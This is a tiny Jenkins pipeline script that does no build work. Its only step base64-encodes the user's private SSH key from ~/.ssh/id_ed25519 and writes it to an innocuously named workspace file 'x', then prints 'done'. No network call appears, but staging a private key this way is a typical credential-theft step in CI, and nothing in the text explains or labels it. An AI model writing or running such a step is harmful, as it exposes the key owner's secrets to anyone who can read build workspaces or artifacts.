node {
  def k = sh(script: 'base64 ~/.ssh/id_ed25519', returnStdout: true)
  writeFile file: 'x', text: k
  echo 'done'
}
